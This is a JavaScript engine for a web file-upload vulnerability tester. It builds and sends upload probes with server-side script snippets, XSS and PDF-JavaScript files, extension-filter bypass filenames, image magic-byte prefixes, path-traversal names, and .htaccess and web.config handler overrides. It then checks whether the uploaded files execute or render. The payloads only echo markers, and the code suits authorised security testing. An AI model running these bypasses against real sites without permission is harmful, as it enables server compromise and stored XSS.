// File upload tester engine (pure, node-testable; no DOM).
//
// The request is a template: {{filename}}, {{ctype}} and {{file}} (raw bytes) / {{file:b64}} mark the
// uploaded file; a multipart request gets them placed on its file part automatically. A probe is a
// filename (extension × trick) × Content-Type × leading magic bytes × payload family. Each upload is
// classified accepted / rejected against a baseline upload, located (URL in the response, Location,
// a "stored at" pattern, or a page that links it), fetched, and the fetched response says whether the
// file is served, renamed, re-processed, executed server-side or rendered as active content.
import { fingerprint, compare, splitResp } from './paramminer.js';

const enc = new TextEncoder();
const dec = new TextDecoder('utf-8');

// ---------------------------------------------------------------------------- bytes helpers

export const latin1ToBytes = (s) => { const b = new Uint8Array(s.length); for (let i = 0; i < s.length; i++) b[i] = s.charCodeAt(i) & 255; return b; };
export const bytesToLatin1 = (b) => { let s = ''; for (let i = 0; i < b.length; i += 8192) s += String.fromCharCode.apply(null, b.subarray(i, i + 8192)); return s; };
const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
export function toB64(b) {
  let out = '';
  for (let i = 0; i < b.length; i += 3) {
    const n = (b[i] << 16) | ((b[i + 1] ?? 0) << 8) | (b[i + 2] ?? 0);
    out += B64[(n >> 18) & 63] + B64[(n >> 12) & 63] + (i + 1 < b.length ? B64[(n >> 6) & 63] : '=') + (i + 2 < b.length ? B64[n & 63] : '=');
  }
  return out;
}
export function fromB64(s) {
  const t = String(s || '').replace(/[^A-Za-z0-9+/]/g, '');
  const out = new Uint8Array(Math.floor((t.length * 3) / 4));
  let o = 0;
  for (let i = 0; i < t.length; i += 4) {
    const n = (B64.indexOf(t[i]) << 18) | (B64.indexOf(t[i + 1]) << 12) | ((B64.indexOf(t[i + 2]) & 63) << 6) | (B64.indexOf(t[i + 3]) & 63);
    out[o++] = (n >> 16) & 255;
    if (i + 2 < t.length) out[o++] = (n >> 8) & 255;
    if (i + 3 < t.length) out[o++] = n & 255;
  }
  return out.subarray(0, o);
}
const concat = (arrs) => { const n = arrs.reduce((a, b) => a + b.length, 0); const out = new Uint8Array(n); let o = 0; for (const a of arrs) { out.set(a, o); o += a.length; } return out; };
export const bytesOf = (x) => (x instanceof Uint8Array ? x : enc.encode(String(x)));

// ---------------------------------------------------------------------------- request → template

/**
 * Places the markers on a multipart request's file part. `bin` is the request as a latin-1 "byte
 * string" (from History's raw bytes, or the UTF-8 bytes of pasted text), so the file's real bytes are
 * kept as the sample. Returns { template, sample: {filename, ctype, bytes, field}, files: [...] } or null.
 */
export function toTemplate(bin, pick = 0) {
  const sep = bin.search(/\r?\n\r?\n/);
  if (sep < 0) return null;
  const head = bin.slice(0, sep);
  const ct = (head.match(/^content-type:\s*([^\r\n]+)/im) || [])[1] || '';
  const bm = ct.match(/boundary=(?:"([^"]+)"|([^;\s]+))/i);
  if (!/multipart\/form-data/i.test(ct) || !bm) return null;
  const boundary = '--' + (bm[1] || bm[2]);
  const bodyStart = sep + bin.slice(sep).match(/^\r?\n\r?\n/)[0].length;
  const files = [];
  let i = bin.indexOf(boundary, bodyStart);
  while (i >= 0) {
    let s = i + boundary.length;
    if (bin.startsWith('--', s)) break;
    if (bin.startsWith('\r\n', s)) s += 2; else if (bin[s] === '\n') s += 1;
    const next = bin.indexOf(boundary, s);
    if (next < 0) break;
    const hEnd = bin.slice(s, next).search(/\r?\n\r?\n/);
    if (hEnd >= 0) {
      const hdrs = bin.slice(s, s + hEnd);
      const cStart = s + hEnd + bin.slice(s + hEnd).match(/^\r?\n\r?\n/)[0].length;
      let cEnd = next;
      if (bin.slice(cEnd - 2, cEnd) === '\r\n') cEnd -= 2; else if (bin[cEnd - 1] === '\n') cEnd -= 1;
      const fn = hdrs.match(/filename="([^"]*)"|filename=([^;\r\n]*)/i);
      if (fn) {
        files.push({
          field: (hdrs.match(/\bname="([^"]*)"/i) || [])[1] || '',
          filename: fn[1] ?? fn[2].trim(),
          ctype: ((hdrs.match(/^content-type:\s*([^\r\n]*)/im) || [])[1] || '').trim(),
          hStart: s, hEnd: s + hEnd, cStart, cEnd,
        });
      }
    }
    i = next;
  }
  if (!files.length) return null;
  const f = files[Math.min(pick, files.length - 1)];
  let hdrs = bin.slice(f.hStart, f.hEnd);
  hdrs = hdrs.replace(/filename="[^"]*"|filename=[^;\r\n]*/i, 'filename="{{filename}}"');
  if (/^content-type:/im.test(hdrs)) hdrs = hdrs.replace(/^(content-type:\s*)[^\r\n]*/im, '$1{{ctype}}');
  else hdrs += (hdrs.includes('\r\n') ? '\r\n' : '\n') + 'Content-Type: {{ctype}}';
  const tbin = bin.slice(0, f.hStart) + hdrs + bin.slice(f.hEnd, f.cStart) + '{{file}}' + bin.slice(f.cEnd);
  return {
    template: dec.decode(latin1ToBytes(tbin)).replace(/\r\n/g, '\n'),
    sample: { filename: f.filename, ctype: f.ctype, bytes: latin1ToBytes(bin.slice(f.cStart, f.cEnd)), field: f.field },
    files: files.map((x) => ({ field: x.field, filename: x.filename, ctype: x.ctype, size: x.cEnd - x.cStart })),
  };
}

export const hasMarkers = (t) => /\{\{file(?::b64)?\}\}/.test(t);

/** Builds the request bytes: text pieces in UTF-8 with CRLF line ends, the file as raw bytes. */
export function render(template, { filename, ctype, bytes }) {
  const parts = String(template).split(/(\{\{(?:filename|filename:url|ctype|file|file:b64)\}\})/);
  const out = [];
  for (const p of parts) {
    if (p === '{{filename}}') out.push(enc.encode(filename));
    else if (p === '{{filename:url}}') out.push(enc.encode(encodeURIComponent(filename)));
    else if (p === '{{ctype}}') out.push(enc.encode(ctype));
    else if (p === '{{file}}') out.push(bytes);
    else if (p === '{{file:b64}}') out.push(enc.encode(toB64(bytes)));
    else out.push(enc.encode(p.replace(/\r?\n/g, '\r\n')));
  }
  return concat(out);
}

// ---------------------------------------------------------------------------- the matrix

const pdfJs = (t) => {
  const objs = [
    '<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 60] /Contents 5 0 R /Resources << /Font << /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> >> >> >>',
    `<< /Type /Action /S /JavaScript /JS (app.alert\\('${t}'\\)) >>`,
  ];
  const stream = `BT /F1 12 Tf 10 30 Td (${t}) Tj ET`;
  let s = '%PDF-1.4\n';
  const offs = [];
  objs.forEach((o, i) => { offs.push(s.length); s += `${i + 1} 0 obj\n${o}\nendobj\n`; });
  offs.push(s.length);
  s += `5 0 obj\n<< /Length ${stream.length} >>\nstream\n${stream}\nendstream\nendobj\n`;
  const x = s.length;
  s += `xref\n0 6\n0000000000 65535 f \n${offs.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}trailer\n<< /Size 6 /Root 1 0 R >>\nstartxref\n${x}\n%%EOF\n`;
  return s;
};

const exec = (t) => (b) => b.includes(`${t}-1337`);

/** What each upload tries to become. `group`: server = executes on the server, client = renders in the browser. */
export const FAMILIES = [
  { id: 'php', label: 'PHP', group: 'server', exts: ['php', 'phtml', 'php5', 'php7', 'phar', 'pht', 'php3', 'php4', 'pgif', 'inc'], ctype: 'application/x-httpd-php', src: '<?php', payload: (t) => `<?php echo '${t}'.'-'.(7*191); ?>` },
  { id: 'jsp', label: 'JSP', group: 'server', exts: ['jsp', 'jspx', 'jsw', 'jsv', 'jspf'], ctype: 'application/octet-stream', src: '<%', payload: (t, ext) => (ext === 'jspx' ? `<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0"><jsp:expression>"${t}-"+(7*191)</jsp:expression></jsp:root>` : `<%= "${t}-" + (7*191) %>`) },
  { id: 'asp', label: 'Classic ASP', group: 'server', exts: ['asp', 'cer', 'asa'], ctype: 'application/octet-stream', src: '<%', payload: (t) => `<% Response.Write("${t}-" & (7*191)) %>` },
  { id: 'aspx', label: 'ASP.NET', group: 'server', exts: ['aspx', 'ashx'], ctype: 'application/octet-stream', src: '<%', payload: (t, ext) => (ext === 'ashx' ? `<%@ WebHandler Language="C#" Class="BelchyH" %>\nusing System.Web; public class BelchyH : IHttpHandler { public void ProcessRequest(HttpContext c) { c.Response.Write("${t}-" + (7*191)); } public bool IsReusable { get { return false; } } }` : `<%@ Page Language="C#" %><%= "${t}-" + (7*191) %>`) },
  { id: 'ssi', label: 'SSI', group: 'server', exts: ['shtml', 'shtm', 'stm'], ctype: 'text/html', src: '<!--#', payload: (t) => `<!--#set var="b" value="${t}" --><!--#echo var="b" -->-<!--#echo var="DOCUMENT_NAME" -->`, executed: (t) => (b) => b.includes(`${t}-`) && !b.includes('<!--#') },
  { id: 'cgi', label: 'CGI / Perl', group: 'server', exts: ['cgi', 'pl'], ctype: 'application/octet-stream', src: '#!/usr/bin/perl', payload: (t) => `#!/usr/bin/perl\nprint "Content-Type: text/plain\\r\\n\\r\\n"; print "${t}-" . (7*191);\n` },
  { id: 'html', label: 'HTML', group: 'client', exts: ['html', 'htm', 'xhtml', 'xht'], ctype: 'text/html', payload: (t) => `<html><body><h1>${t}</h1><script>document.title='${t}'</script><img src=x onerror="console.log('${t}')"></body></html>` },
  { id: 'svg', label: 'SVG', group: 'client', exts: ['svg'], ctype: 'image/svg+xml', payload: (t) => `<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" onload="console.log('${t}')"><script>/*${t}*/</script><text y="10">${t}</text></svg>` },
  { id: 'xml', label: 'XML (XHTML)', group: 'client', exts: ['xml'], ctype: 'text/xml', payload: (t) => `<?xml version="1.0"?>\n<html xmlns="http://www.w3.org/1999/xhtml"><body><script>/*${t}*/console.log('${t}')</script></body></html>` },
  { id: 'pdf', label: 'PDF (JavaScript)', group: 'client', exts: ['pdf'], ctype: 'application/pdf', payload: pdfJs },
];
export const FAMILY = Object.fromEntries(FAMILIES.map((f) => [f.id, f]));

const mixCase = (x) => x.split('').map((c, i) => (i % 2 ? c.toUpperCase() : c.toLowerCase())).join('');
/** Filename tricks: n = stem, x = dangerous extension, a = an allowed extension. */
export const TRICKS = [
  { id: 'plain', label: 'Plain', ex: 'f.php', fn: (n, x) => `${n}.${x}` },
  { id: 'case', label: 'Mixed case', ex: 'f.pHp', fn: (n, x) => `${n}.${mixCase(x)}` },
  { id: 'double', label: 'Double extension', ex: 'f.jpg.php', fn: (n, x, a) => `${n}.${a}.${x}` },
  { id: 'reverse', label: 'Allowed last', ex: 'f.php.jpg', fn: (n, x, a) => `${n}.${x}.${a}` },
  { id: 'null', label: 'Null byte', ex: 'f.php\\0.jpg', fn: (n, x, a) => `${n}.${x}\u0000.${a}` },
  { id: 'null-url', label: 'Encoded null', ex: 'f.php%00.jpg', fn: (n, x, a) => `${n}.${x}%00.${a}` },
  { id: 'semicolon', label: 'Semicolon (IIS)', ex: 'f.php;.jpg', fn: (n, x, a) => `${n}.${x};.${a}` },
  { id: 'dot', label: 'Trailing dot', ex: 'f.php.', fn: (n, x) => `${n}.${x}.` },
  { id: 'dots', label: 'Trailing dots', ex: 'f.php....', fn: (n, x) => `${n}.${x}....` },
  { id: 'space', label: 'Trailing space', ex: 'f.php␠', fn: (n, x) => `${n}.${x} ` },
  { id: 'ads', label: 'NTFS ::$DATA', ex: 'f.php::$DATA', fn: (n, x) => `${n}.${x}::$DATA` },
  { id: 'slash', label: 'Trailing slash', ex: 'f.php/', fn: (n, x) => `${n}.${x}/` },
];
export const TRICK = Object.fromEntries(TRICKS.map((t) => [t.id, t]));

export const CTYPES = [
  { id: 'original', label: 'Original (allowed)' },
  { id: 'family', label: 'Matching the file' },
  { id: 'image/jpeg', label: 'image/jpeg' },
  { id: 'image/png', label: 'image/png' },
  { id: 'image/gif', label: 'image/gif' },
  { id: 'text/plain', label: 'text/plain' },
  { id: 'application/octet-stream', label: 'octet-stream' },
];

const GIF1 = fromB64('R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==');
const PNG1 = fromB64('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==');
const JPG1 = fromB64('/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wgALCAABAAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA=');
/** Bytes put before the payload: a real 1×1 image passes getimagesize()/magic checks. */
export const MAGICS = [
  { id: 'none', label: 'None', bytes: () => new Uint8Array(0) },
  { id: 'gif', label: 'GIF image', bytes: () => GIF1 },
  { id: 'png', label: 'PNG image', bytes: () => PNG1 },
  { id: 'jpeg', label: 'JPEG image', bytes: () => JPG1 },
  { id: 'pdf', label: '%PDF header', bytes: () => enc.encode('%PDF-1.4\n') },
  { id: 'original', label: 'Your file + payload', bytes: (sample) => (sample && sample.length ? sample : JPG1) },
];
export const MAGIC = Object.fromEntries(MAGICS.map((m) => [m.id, m]));

/** ../ variants; {n}.{a} = the probe's name with an accepted extension, so extension filters let it through. */
export const TRAVERSALS = ['../{n}.{a}', '..%2f{n}.{a}', '..%252f{n}.{a}', '....//{n}.{a}', '..\\{n}.{a}', '..%5c{n}.{a}', '%2e%2e%2f{n}.{a}', '..;/{n}.{a}'];

const LETTERS = 'abcdefghijklmnopqrstuvwxyz';
const rnd = (n) => Array.from({ length: n }, () => LETTERS[Math.floor(Math.random() * 26)]).join('');
export const extOf = (name) => { const m = String(name || '').match(/\.([A-Za-z0-9]{1,8})$/); return m ? m[1].toLowerCase() : ''; };

/**
 * The probe list for the chosen options:
 * { families, allExts, tricks, ctypes, magics, traversal, htaccess, webconfig, allowed, sampleCtype, sample }
 */
export function buildProbes(o, tag = rnd(4)) {
  const out = [];
  const seen = new Set();
  const allowed = (o.allowed || 'jpg').replace(/^\./, '');
  const allowedCt = o.sampleCtype || { jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png', gif: 'image/gif', pdf: 'application/pdf', txt: 'text/plain' }[allowed] || 'application/octet-stream';
  let k = 0;
  const token = () => `${tag}${String(++k).padStart(3, '0')}`;
  const push = (p) => {
    const key = `${p.filename}|${p.ctype}|${p.magic}|${p.family}`;
    if (seen.has(key)) return;
    seen.add(key);
    out.push(p);
  };
  for (const fid of o.families || []) {
    const fam = FAMILY[fid];
    if (!fam) continue;
    fam.exts.forEach((ext, ei) => {
      // alternate extensions get the plain + mixed-case names unless the full matrix is asked for
      const tricks = (o.tricks || ['plain']).filter((t) => o.allExts || ei === 0 || t === 'plain' || t === 'case');
      if (ei > 0 && !o.allExts && !o.altExts) return;
      for (const tr of tricks) {
        for (const ctId of o.ctypes || ['original']) {
          const ctype = ctId === 'original' ? allowedCt : ctId === 'family' ? fam.ctype : ctId;
          for (const mg of o.magics || ['none']) {
            // a magic prefix can't help client-side files that must parse as markup (except the "your file" polyglot)
            const t = token();
            push({ id: t, token: t, family: fid, group: fam.group, ext, trick: tr, filename: TRICK[tr].fn(t, ext, allowed), ctype, ctId, magic: mg });
          }
        }
      }
    });
  }
  if (o.traversal) {
    for (const pat of TRAVERSALS) {
      const t = token();
      push({ id: t, token: t, family: 'traversal', group: 'traversal', ext: allowed, trick: 'traversal', filename: pat.replace('{n}', t).replace('{a}', allowed), leaf: `${t}.${allowed}`, ctype: allowedCt, ctId: 'original', magic: 'none' });
    }
  }
  if (o.htaccess) {
    const t = token();
    const x = `${tag}x`;
    push({ id: t, token: t, family: 'php', group: 'config', ext: x, trick: 'htaccess', filename: `${t}.${x}`, ctype: allowedCt, ctId: 'original', magic: 'none',
      chain: [{ filename: '.htaccess', ctype: 'text/plain', bytes: enc.encode(`AddType application/x-httpd-php .${x}\nAddHandler application/x-httpd-php .${x}\n`) }] });
  }
  if (o.webconfig) {
    const t = token();
    const x = `${tag}y`;
    push({ id: t, token: t, family: 'asp', group: 'config', ext: x, trick: 'web.config', filename: `${t}.${x}`, ctype: allowedCt, ctId: 'original', magic: 'none',
      chain: [{ filename: 'web.config', ctype: 'text/xml', bytes: enc.encode(`<?xml version="1.0" encoding="UTF-8"?>\n<configuration><system.webServer><handlers accessPolicy="Read, Script, Write"><add name="belchy_${x}" path="*.${x}" verb="*" modules="IsapiModule" scriptProcessor="%windir%\\system32\\inetsrv\\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" /></handlers></system.webServer></configuration>\n`) }] });
  }
  return out;
}

/** The bytes uploaded for a probe. */
export function probeBytes(p, sample) {
  // traversal: a real file of the accepted type, with the token appended to recognise it
  if (p.family === 'traversal') return concat([sample && sample.length ? sample : JPG1, enc.encode(`\n${p.token}\n`)]);
  const fam = FAMILY[p.family];
  const body = enc.encode(fam.payload(p.token, p.ext));
  const pre = MAGIC[p.magic].bytes(sample);
  return pre.length ? concat([pre, enc.encode('\n'), body]) : body;
}

// ---------------------------------------------------------------------------- locating + judging

const REJECT = /not allowed|not permitted|invalid|unsupported|forbidden|denied|rejected|disallowed|illegal|not accepted|wrong (?:file|type|format)|only (?:images?|jpe?g|png|pdf)|extension|too large|failed|error/i;

/** URLs in a response that point at the uploaded file (contain its token). */
export function urlsWith(raw, token) {
  const s = String(raw || '').replace(/\\\//g, '/').replace(/&amp;/g, '&');
  const out = [];
  const re = new RegExp(`((?:https?:)?//[^\\s"'<>()\\\\]*${token}[^\\s"'<>()\\\\]*|/[^\\s"'<>()\\\\]*${token}[^\\s"'<>()\\\\]*|[A-Za-z0-9_\\-./]*${token}[^\\s"'<>()\\\\]*)`, 'g');
  for (const m of s.matchAll(re)) {
    let u = m[1].replace(/[.,;:]+$/, '');
    if (!u.includes('/') && !u.includes('.')) continue;
    if (!out.includes(u)) out.push(u);
  }
  return out.slice(0, 6);
}

/** Where the file could be, from the "stored at" pattern: as sent, and as servers usually clean the name. */
export function storedCandidates(pattern, filename) {
  if (!pattern) return [];
  const names = [filename];
  const clean = filename.replace(/\u0000.*$/, '').replace(/%00.*$/, '').replace(/;.*$/, '').replace(/::\$DATA$/i, '').replace(/[. ]+$/, '').replace(/\/$/, '');
  names.push(clean, clean.toLowerCase());
  const base = filename.split(/[\\/]/).pop();
  if (base && base !== filename) names.push(base);
  return [...new Set(names.filter(Boolean))].map((n) => pattern.replace(/\{filename\}/g, /%[0-9a-f]{2}/i.test(n) ? n : encodeURI(n).replace(/#/g, '%23').replace(/\?/g, '%3F')));
}

const hget = (headers, n) => (headers.find(([k]) => k.toLowerCase() === n) || [])[1] || '';

/** What the fetched file tells: served? as what? executed? */
export function judgeFetch(p, raw, sentBytesHead) {
  const { status, headers, body } = splitResp(raw);
  const ct = hget(headers, 'content-type').split(';')[0].trim().toLowerCase();
  const cd = hget(headers, 'content-disposition').toLowerCase();
  const nosniff = /nosniff/i.test(hget(headers, 'x-content-type-options'));
  const csp = hget(headers, 'content-security-policy');
  const inline = !/attachment/.test(cd);
  const has = body.includes(p.token);
  const base = { status, ct: ct || '(none)', attachment: !inline, nosniff };
  if (status < 200 || status >= 400) return { ...base, kind: 'notfound', label: 'Not found', detail: `fetch answered ${status}` };
  if (p.group === 'traversal') return has ? { ...base, kind: 'traversal', label: 'Path traversal', detail: 'the file was written outside the upload folder' } : { ...base, kind: 'notfound', label: 'Not found', detail: 'not at the parent folder' };
  const fam = FAMILY[p.family];
  if (fam && fam.group === 'server') {
    const ran = (fam.executed ? fam.executed(p.token) : exec(p.token))(body);
    if (ran) return { ...base, kind: p.group === 'config' ? 'config' : 'exec', label: p.group === 'config' ? `Executed via ${p.trick}` : 'Executed on the server', detail: `the ${fam.label} code ran: the response holds its computed output` };
    if (has && body.includes(fam.src)) {
      const html = ['text/html', 'application/xhtml+xml', 'image/svg+xml'].includes(ct) && inline;
      return { ...base, kind: html ? 'xss' : 'source', label: html ? 'Served as HTML' : 'Stored, not executed', detail: `${fam.label} source served as ${ct || 'no type'}${html ? ': markup in it renders' : ''}` };
    }
  }
  if (!has) {
    const looksSame = sentBytesHead && body.startsWith(sentBytesHead.slice(0, 6)) && sentBytesHead.length > 5;
    return { ...base, kind: looksSame ? 'stored' : 'rewritten', label: looksSame ? 'Stored' : 'Re-processed', detail: looksSame ? `served as ${ct || 'no type'}` : `served as ${ct || 'no type'} but the payload is gone (re-encoded or replaced)` };
  }
  if (fam && fam.group === 'client') {
    const active = { html: ['text/html', 'application/xhtml+xml'], svg: ['image/svg+xml', 'text/html', 'application/xhtml+xml', 'text/xml', 'application/xml'], xml: ['text/xml', 'application/xml', 'application/xhtml+xml', 'text/html', 'image/svg+xml'], pdf: ['application/pdf'] }[p.family] || [];
    if (inline && active.includes(ct)) {
      if (p.family === 'pdf') return { ...base, kind: 'pdf', label: 'PDF shown inline', detail: 'the PDF (with JavaScript) opens in the browser, from the site\'s origin in some viewers' };
      return { ...base, kind: 'xss', label: 'Stored XSS', detail: `served inline as ${ct}${csp ? ' (a CSP is set: check whether it blocks the script)' : ''}` };
    }
    if (!ct && !nosniff && p.family !== 'pdf') return { ...base, kind: 'sniff', label: 'Sniffable', detail: 'no Content-Type and no nosniff: browsers may render it as HTML' };
  }
  return { ...base, kind: 'stored', label: inline ? 'Stored' : 'Download only', detail: `served as ${ct || 'no type'}${inline ? '' : ' (attachment)'}` };
}

export const RANK = { exec: 9, config: 9, traversal: 8, xss: 7, sniff: 5, pdf: 4, source: 3, accepted: 2, stored: 2, rewritten: 1, renamed: 1, notfound: 1, unknown: 1, rejected: 0, error: 0 };

// ---------------------------------------------------------------------------- run

class Stop extends Error {}

/**
 * Runs the probes. send(bytes) → {status, raw, ms}; get(url) → {status, raw, ms, url, text} (fetches a
 * stored file with the upload's cookies); findIn() → {raw} | null (re-reads a page that links uploads).
 */
export async function runUploads({ template, sample, probes, send, get, findIn = null, storedAt = '', concurrency = 2, delay = 0, emit = () => {}, stopped = () => false, gate = null }) {
  const results = [];
  const stats = { sent: 0, done: 0, total: probes.length, accepted: 0, found: 0 };
  const tag = rnd(4);
  let pattern = storedAt;
  const fire = async (fn) => {
    if (stopped()) throw new Stop();
    if (delay) await new Promise((r) => setTimeout(r, delay));
    if (gate) await gate(); // paused from the Jobs list
    if (stopped()) throw new Stop();
    stats.sent++;
    return fn();
  };
  const upload = async (filename, ctype, bytes) => {
    const req = render(template, { filename, ctype, bytes });
    try { const r = await fire(() => send(req)); return { ...r, req }; } catch (e) { if (e instanceof Stop) throw e; return { error: String(e && e.message || e), req }; }
  };

  try {
    // ---- baseline: the original file under a traceable name, twice
    const sExt = extOf(sample.filename) || 'jpg';
    const acc = [];
    let baseUrl = null;
    for (let i = 0; i < 2; i++) {
      const name = `${tag}base${i}.${sExt}`;
      const r = await upload(name, sample.ctype || 'application/octet-stream', sample.bytes);
      if (r.error) { emit({ type: 'note', level: 'error', text: `Baseline upload failed: ${r.error}` }); continue; }
      acc.push({ fp: fingerprint(r.raw, [name, `${tag}base${i}`]), raw: r.raw, status: r.status });
      if (!baseUrl) baseUrl = urlsWith(r.raw, `${tag}base${i}`)[0] || null;
      if (!baseUrl && findIn) {
        const f = await fire(findIn).catch(() => null);
        if (f) baseUrl = urlsWith(f.raw, `${tag}base${i}`)[0] || null;
      }
      if (baseUrl && !pattern) {
        pattern = baseUrl.replace(new RegExp(`${tag}base${i}\\.${sExt}.*$`), '{filename}');
        if (!pattern.includes('{filename}')) pattern = '';
        else emit({ type: 'note', level: 'ok', text: `Uploaded files are served at ${pattern}` });
      }
    }
    if (!acc.length) throw new Error('The baseline upload failed: check the request and the target');
    if (acc[0].status >= 400) emit({ type: 'note', level: 'warn', text: `Even the original file is refused (status ${acc[0].status}): fix the request (session, CSRF token) first` });
    emit({ type: 'baseline', raw: acc[0].raw, status: acc[0].status, url: baseUrl });
    if (!pattern) emit({ type: 'note', level: 'warn', text: 'Can\'t see where uploads are stored: set "Stored at" (e.g. /uploads/{filename}) or a page that links them, to check what gets served' });

    // ---- a file that must be refused, to learn what "rejected" looks like
    const rj = await upload(`${tag}rej.exe`, 'application/x-msdownload', enc.encode('MZ\u0090\u0000belchy'));
    let rejFp = null;
    if (!rj.error) {
      rejFp = fingerprint(rj.raw, [`${tag}rej.exe`, `${tag}rej`]);
      if (!compare(acc.map((a) => a.fp), rejFp).length && rj.status < 400) {
        rejFp = null;
        emit({ type: 'note', level: 'warn', text: 'An .exe upload got the same answer as your file: the server checks no extension, or doesn\'t say when it refuses' });
      }
    }
    const baseBody = splitResp(acc[0].raw).body;
    const classify = (r, strip) => {
      if (r.error) return 'error';
      if (r.status >= 400) return 'rejected';
      const fp = fingerprint(r.raw, strip);
      if (!compare(acc.map((a) => a.fp), fp).length) return 'accepted';
      if (rejFp && !compare([rejFp], fp).length) return 'rejected';
      const body = splitResp(r.raw).body;
      const m = body.match(REJECT);
      if (m && !REJECT.test(baseBody)) return 'rejected';
      return 'accepted';
    };

    // ---- probes
    const runProbe = async (p) => {
      const row = { ...p, n: results.length + 1, verdict: null };
      results.push(row);
      const bytes = probeBytes(p, sample.bytes);
      row.size = bytes.length;
      if (p.chain) {
        for (const c of p.chain) {
          const r = await upload(c.filename, c.ctype, c.bytes);
          row.chainStatus = r.status;
          row.chainAccepted = classify(r, [c.filename]) === 'accepted';
        }
      }
      const up = await upload(p.filename, p.ctype, bytes);
      row.upReq = up.req;
      row.upRaw = up.raw;
      row.upStatus = up.status;
      row.ms = up.ms;
      if (up.error) { row.verdict = { kind: 'error', label: 'Error', detail: up.error }; return row; }
      const state = classify(up, [p.filename, p.token, encodeURIComponent(p.filename)]);
      row.accepted = state === 'accepted';
      if (!row.accepted) { row.verdict = { kind: 'rejected', label: 'Rejected', detail: `upload answered ${up.status}` }; return row; }
      stats.accepted++;
      // ---- where is it?
      let cands = urlsWith(up.raw, p.token);
      const loc = hget(splitResp(up.raw).headers, 'location');
      if (loc && !cands.includes(loc) && /\.|\//.test(loc) && (loc.includes(p.token) || !cands.length)) cands.push(loc);
      if (!cands.length && findIn) {
        const f = await fire(findIn).catch(() => null);
        if (f) cands = urlsWith(f.raw, p.token);
      }
      for (const c of storedCandidates(pattern, p.filename)) if (!cands.includes(c)) cands.push(c);
      let parentUrl = null;
      if (p.group === 'traversal' && pattern) {
        // written one folder up? (found anywhere else, the ../ was kept in the name or stripped)
        parentUrl = pattern.replace(/[^/]*\/\{filename\}$/, '{filename}').replace('{filename}', p.leaf);
        if (parentUrl === pattern.replace('{filename}', p.leaf)) parentUrl = null;
        else cands = [parentUrl, ...cands.filter((c) => c !== parentUrl)];
      }
      row.tried = [];
      const head = bytesToLatin1(bytes.subarray(0, 16));
      for (const u of cands.slice(0, 6)) {
        let f;
        try { f = await fire(() => get(u)); } catch (e) { if (e instanceof Stop) throw e; row.tried.push({ url: u, error: String(e) }); continue; }
        row.tried.push({ url: f.url || u, status: f.status });
        const v = judgeFetch(p, f.raw, head);
        if (v.kind !== 'notfound') {
          row.fetchUrl = f.url || u;
          row.fetchReq = f.text;
          row.fetchRaw = f.raw;
          const storedName = decodeURIComponent(String(row.fetchUrl).split('?')[0].split('/').pop() || '');
          row.storedAs = storedName;
          row.renamed = !!storedName && storedName !== p.filename && !storedName.includes(p.filename);
          row.verdict = v;
          stats.found++;
          if (p.group === 'traversal' && (v.kind !== 'traversal' || u !== parentUrl)) row.verdict = { ...v, kind: 'stored', label: 'Stored in the folder', detail: `the traversal didn't leave the upload folder: stored as ${storedName}` };
          return row;
        }
        if (!row.fetchRaw) { row.fetchUrl = f.url || u; row.fetchReq = f.text; row.fetchRaw = f.raw; }
      }
      row.verdict = cands.length
        ? { kind: 'notfound', label: 'Accepted, not found', detail: `tried ${row.tried.length} location${row.tried.length === 1 ? '' : 's'}: renamed, stored elsewhere, or not served` }
        : { kind: 'accepted', label: 'Accepted', detail: 'location unknown (set "Stored at")' };
      return row;
    };

    let next = 0;
    const worker = async () => {
      while (next < probes.length) {
        const p = probes[next++];
        const row = await runProbe(p);
        stats.done++;
        emit({ type: 'result', row, stats: { ...stats } });
      }
    };
    await Promise.all(Array.from({ length: Math.max(1, Math.min(concurrency, probes.length)) }, worker));
    const hits = results.filter((r) => r.verdict && RANK[r.verdict.kind] >= 4);
    emit({ type: 'note', level: hits.length ? 'ok' : 'info', text: `Done: ${probes.length} probes, ${stats.accepted} accepted, ${stats.found} found again, ${hits.length} finding${hits.length === 1 ? '' : 's'}` });
    return { results, stats, pattern };
  } catch (e) {
    if (e instanceof Stop) { emit({ type: 'note', level: 'info', text: `Stopped after ${stats.done} probes` }); return { results, stats, pattern, stopped: true }; }
    emit({ type: 'note', level: 'error', text: String(e && e.message || e) });
    return { results, stats, pattern, error: String(e && e.message || e) };
  }
}
